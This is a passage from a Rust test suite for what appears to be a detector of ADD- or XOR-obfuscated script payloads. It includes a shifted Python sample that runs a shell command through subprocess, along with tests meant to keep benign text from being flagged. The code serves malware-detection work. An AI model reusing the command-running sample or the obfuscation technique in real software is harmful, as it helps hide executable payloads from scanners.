        assert_eq!(p.bytes(), &[0x03]);
        assert_eq!(p.decode(&enc_sh), sh);

        // 5. Python script without shebang shifted by +0x25 (recovered via space mode)
        let python = b"import os, subprocess\ndef run(cmd):\n    return subprocess.check_output(cmd, shell=True)\nprint(run('id'))\n";
        let enc_python = add_shift(python, 0x25);
        let p = detect_encoded_payload(&enc_python).expect("ADD-shifted Python script");
        assert_eq!(p.transform(), PayloadTransform::Add);
        assert_eq!(p.file_type(), FileType::Python);
        assert_eq!(p.bytes(), &[0x25]);
        assert_eq!(p.decode(&enc_python), python);

        // 6. Plaintext & high-entropy random data must return None immediately.
        assert!(detect_encoded_payload(sh).is_none());
        let mut prng = 0x1234_5678_9abc_def0_u64;
        let random: Vec<u8> = (0..4096)
            .map(|_| {
                prng ^= prng << 13;
                prng ^= prng >> 7;
                prng ^= prng << 17;
                (prng & 0xff) as u8
            })
            .collect();
        assert!(detect_encoded_payload(&random).is_none());
    }
    /// A list of file names was once "recovered" as PHP under a 10-byte key.
    #[test]
    fn short_text_with_a_long_key_is_not_a_script() {
        let list = b"Nemotron-3-Super-120B-A12B-BF16.yaml\nNemotron-3-Super-120B-A12B-FP8.yaml\n";
        assert!(recover_generic(list).is_none());
    }

    /// Ruffle's `bitmapdata_setvector` test log: pixel vectors are readable
    /// text with almost no spaces, and were once "recovered" as a shell script
    /// under an 11-byte key.
    #[test]
    fn numeric_list_text_is_not_a_script() {
        let log = r#"// bData.setVector((x=0, y=0, w=3, h=3), [4294967295,4294967295,4294967295,4294901760,4294901760,4294901760,2164260863,2164260863,2164260863]);
Bitmap: [4294967295,4294967295,4294967295,4294901760,4294901760,4294901760,2164260863,2164260863,2164260863]

// bData.setVector((x=0, y=0, w=3, h=3), [4294901760,4294901760,4294901760,4294967295,4294967295,4294967295,2164260863,2164260863,2164260863,4294901760]);
Bitmap: [4294901760,4294901760,4294901760,4294967295,4294967295,4294967295,2164260863,2164260863,2164260863]

// bData.setVector((x=-10, y=-10, w=100, h=100), [4294967295,4294967295,4294967295,4294901760,4294901760,4294901760,4278255360,4278255360,4278255360]);
Bitmap: [4294967295,4294967295,4294967295,4294901760,4294901760,4294901760,4278255360,4278255360,4278255360]

// bData.setVector((x=0, y=0, w=0, h=0), []);
Bitmap: [4294967295,4294967295,4294967295,4294901760,4294901760,4294901760,4278255360,4278255360,4278255360]

// bData.setVector((x=4294967296, y=0, w=3, h=3), [4278255360,4278255360,4278255360,4278255360,4278255360,4278255360,4278255360,4278255360,4278255360]);
Bitmap: [4294967295,4294967295,4294967295,4294901760,4294901760,4294901760,4278255360,4278255360,4278255360]

// bData.setVector(null, null);
Error: TypeError: Error #2007: Parameter rect must be non-null.
Bitmap: [4294967295,4294967295,4294967295,4294901760,4294901760,4294901760,4278255360,4278255360,4278255360]

// bData.setVector((x=0, y=0, w=3, h=3), null);
Error: TypeError: Error #2007: Parameter imputVector must be non-null.
Bitmap: [4294967295,4294967295,4294967295,4294901760,4294901760,4294901760,4278255360,4278255360,4278255360]

// bData.setVector((x=0, y=0, w=3, h=3), [4294967295,4294967295,4294967295,4294901760,4294901760,4294901760,4294901760,4294901760]);
Error: RangeError: Error #2006: The supplied index is out of bounds.
Bitmap: [4294967295,4294967295,4294967295,4294901760,4294901760,4294901760,4278255360,4278255360,4278255360]

"#;
        assert!(recover_generic(log.as_bytes()).is_none());
    }
}
